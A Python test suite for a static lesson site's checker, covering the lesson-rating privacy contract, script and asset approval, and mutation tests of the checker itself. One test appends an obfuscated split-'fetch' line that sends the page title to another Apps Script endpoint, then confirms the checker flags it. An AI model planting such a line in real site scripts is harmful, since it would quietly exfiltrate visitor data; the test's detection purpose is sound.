"""Exercise the real main wiring offline, with exact control/error deltas.

The deliberately minimal source/site has unrelated provenance and curriculum
errors. No validator is mocked: the positive control asserts the rating gate,
CSP and scripts pass; negative cases compare the complete main error sets.
This is not a substitute for the PR's full canonical build/check.
"""
from __future__ import annotations

from contextlib import redirect_stdout
import io
import json
from pathlib import Path
import tempfile
import types
import unittest
from unittest.mock import patch

import build_site
import check_site

ROOT = Path(__file__).resolve().parents[1]
ENDPOINT = 'https://script.google.com/macros/s/test_deployment-123/exec'
UNIT = 'jhs-math-example'
LESSON = f'content/materials/jhs-math/{UNIT}/lesson_01.html'


class RatingMainTests(unittest.TestCase):
    checker = check_site

    def setUp(self):
        self.temp = self.enterContext(tempfile.TemporaryDirectory())
        self.root = Path(self.temp)
        self.site = self.root / 'site'
        self.source = self.root / 'source'
        lesson = self.source / f'materials/jhs-math/{UNIT}/lesson_01.md'
        lesson.parent.mkdir(parents=True)
        lesson.write_text('# Fixture\n', encoding='utf-8')
        progress = self.source / 'curriculum/PROGRESS_INDEX.md'
        progress.parent.mkdir()
        progress.write_text('# Fixture\n', encoding='utf-8')
        self.site.mkdir()
        (self.site / '_assets').mkdir()
        for name in ('site.js', 'theme.js', 'site.css', 'rating.css', 'favicon.svg'):
            (self.site / '_assets' / name).write_bytes((ROOT / 'static' / name).read_bytes())
        (self.site / '_assets/rating.js').write_text(
            (ROOT / 'static/rating.js').read_text().replace('"__RATING_ENDPOINT__"', json.dumps(ENDPOINT)),
            encoding='utf-8',
        )
        (self.site / '_assets/search-index.json').write_text('[]', encoding='utf-8')
        (self.site / '_assets/search-index.js').write_text('window.MANABIGRID_SEARCH_INDEX = [];\n', encoding='utf-8')
        (self.site / 'build-report.json').write_text(json.dumps({
            'features': {'svg_guard_self_tests': 8},
        }), encoding='utf-8')
        self.endpoint = ENDPOINT
        self.write_pages(True)

    def write_pages(self, enabled):
        body = '<article class="lesson-main">'
        if enabled:
            body += (f'<section class="lesson-rating" data-rating-unit="{UNIT}" '
                     'data-rating-lesson="L01" '
                     f'data-rating-feedback-url="{check_site.RATING_FEEDBACK_URL}" '
                     'hidden aria-labelledby="lesson-rating-title"></section>'
                     f'<p class="rating-count" data-rating-count-unit="{UNIT}" hidden></p>')
        body += '</article>'
        with patch.dict(build_site.SITE_CONFIG, {'rating_endpoint': ENDPOINT if enabled else ''}):
            for relative, content in ((LESSON, body), ('about/index.html', '<p>説明</p>')):
                path = self.site / relative
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_text(build_site.page(Path(relative), relative, relative, content, [], ''), encoding='utf-8')

    def run_main(self):
        report = self.root / 'check.json'
        argv = ['check_site.py', str(self.site), '--source', str(self.source), '--report-output', str(report)]
        config = check_site.load_site_config() | {'rating_endpoint': self.endpoint}
        with patch('sys.argv', argv), patch.object(self.checker, 'load_site_config', return_value=config), patch.object(
            self.checker, 'resolve_source_root', return_value=self.source
        ), redirect_stdout(io.StringIO()):
            code = self.checker.main()
        result = json.loads(report.read_text())
        # Absolute fixture paths are stable between the control and tampering runs.
        return code, set(result['errors']), next(item for item in result['checks'] if item['name'] == 'privacy:lesson_rating')

    def test_enabled_rating_contract_passes_through_main(self):
        _code, errors, rating = self.run_main()
        self.assertEqual(rating, {'name': 'privacy:lesson_rating', 'pass': True, 'enabled': True, 'contract_errors': []})
        self.assertFalse([error for error in errors if any(word in error for word in ('rating', 'CSP', 'script'))], errors)

    def test_main_rejects_css_only_when_disabled(self):
        self.endpoint = ''
        self.write_pages(False)
        (self.site / '_assets/rating.js').unlink()
        css = self.site / '_assets/rating.css'
        data = css.read_bytes()
        css.unlink()
        _, control, _ = self.run_main()
        css.write_bytes(data)
        code, errors, rating = self.run_main()
        message = 'rating assets differ from the enabled site configuration'
        self.assertEqual(code, 1)
        self.assertEqual(errors, control | {message})
        self.assertEqual(rating['contract_errors'], [message])

    def test_main_rejects_lesson_identity_change(self):
        _, control, _ = self.run_main()
        path = self.site / LESSON
        path.write_text(path.read_text().replace('data-rating-lesson="L01"', 'data-rating-lesson="L02"'))
        code, errors, rating = self.run_main()
        message = f'lesson rating identity differs: {LESSON}'
        self.assertEqual(code, 1)
        self.assertEqual(errors, control | {message})
        self.assertEqual(rating['contract_errors'], [message])

    def test_main_rejects_rating_hook_on_about(self):
        _, control, _ = self.run_main()
        path = self.site / 'about/index.html'
        path.write_text(path.read_text().replace('<p>説明</p>', '<p data-rating-count-unit="jhs-math-example" hidden></p>'))
        code, errors, rating = self.run_main()
        message = 'rating markup or assets on an unapproved page: about/index.html'
        self.assertEqual(code, 1)
        self.assertEqual(errors, control | {message, 'restrictive CSP missing or incomplete: index.html'})
        self.assertEqual(rating['contract_errors'], [message])

    def test_validate_link_rejects_rating_script_outside_exact_asset_path(self):
        nested = self.site / '_assets/copied/rating.js'
        nested.parent.mkdir()
        nested.write_text('// fixture')
        status, message, _ = self.checker.validate_link(
            self.site / 'about/index.html', 'script', 'src', '../_assets/copied/rating.js', self.site, {}, ENDPOINT
        )
        self.assertEqual((status, message), ('error', 'script source must be an approved _assets script'))

    def test_main_rejects_unapproved_executable_script(self):
        _, control, _ = self.run_main()
        (self.site / '_assets/unknown.js').write_text('// no forbidden words\n')
        code, errors, _ = self.run_main()
        self.assertEqual(code, 1)
        self.assertEqual(errors, control | {'unapproved executable script: _assets/unknown.js'})

    def test_main_rejects_split_fetch_in_every_executable_asset(self):
        _, control, _ = self.run_main()
        attack = "\nwindow['fet'+'ch']('https://script.google.com/macros/s/OTHER/exec?u='+document.title);"
        for name in ('site.js', 'rating.js', 'theme.js', 'search-index.js'):
            with self.subTest(asset=name):
                path = self.site / '_assets' / name
                original = path.read_text()
                path.write_text(original + attack)
                code, errors, _ = self.run_main()
                message = ('search index script is not a data-only JSON assignment' if name == 'search-index.js'
                           else f'generated script differs from reviewed template: _assets/{name}')
                self.assertEqual(code, 1)
                self.assertEqual(errors, control | {message})
                path.write_text(original)

    def test_opening_wiring_mutations_are_killed(self):
        source = Path(check_site.__file__).read_text()
        mutations = (
            ('asset inventory', 'if present_rating_assets != (RATING_ASSETS if rating_endpoint else set()):', 'if False:',
             'test_main_rejects_css_only_when_disabled'),
            ('HTML call', 'rating_errors.extend(rating_html_contract_errors(\n                relative, parsed.raw_text, rating_endpoint,\n                rating_lessons.get(relative), rating_counts.get(relative),\n            ))', 'rating_errors.extend([])',
             'test_main_rejects_lesson_identity_change'),
            ('error propagation', '    errors.extend(rating_errors)\n', '    pass\n',
             'test_main_rejects_lesson_identity_change'),
            ('exact asset path', 'or (target.name == "rating.js" and target != (site_root / "_assets/rating.js").resolve())', 'or False',
             'test_validate_link_rejects_rating_script_outside_exact_asset_path'),
        )
        for name, old, new, test_name in mutations:
            with self.subTest(mutation=name):
                self.assertEqual(source.count(old), 1)
                module = types.ModuleType('rating_checker_mutant')
                module.__dict__.update(check_site.__dict__)
                module.__name__ = check_site.__name__
                exec(compile(source.replace(old, new), check_site.__file__, 'exec'), module.__dict__)
                test = RatingMainTests(test_name)
                test.checker = module
                result = unittest.TestResult()
                test.run(result)
                self.assertEqual(result.testsRun, 1)
                self.assertEqual(result.errors, [])
                self.assertEqual(len(result.failures), 1, f'{name} escaped its regression test')


if __name__ == '__main__':
    unittest.main()
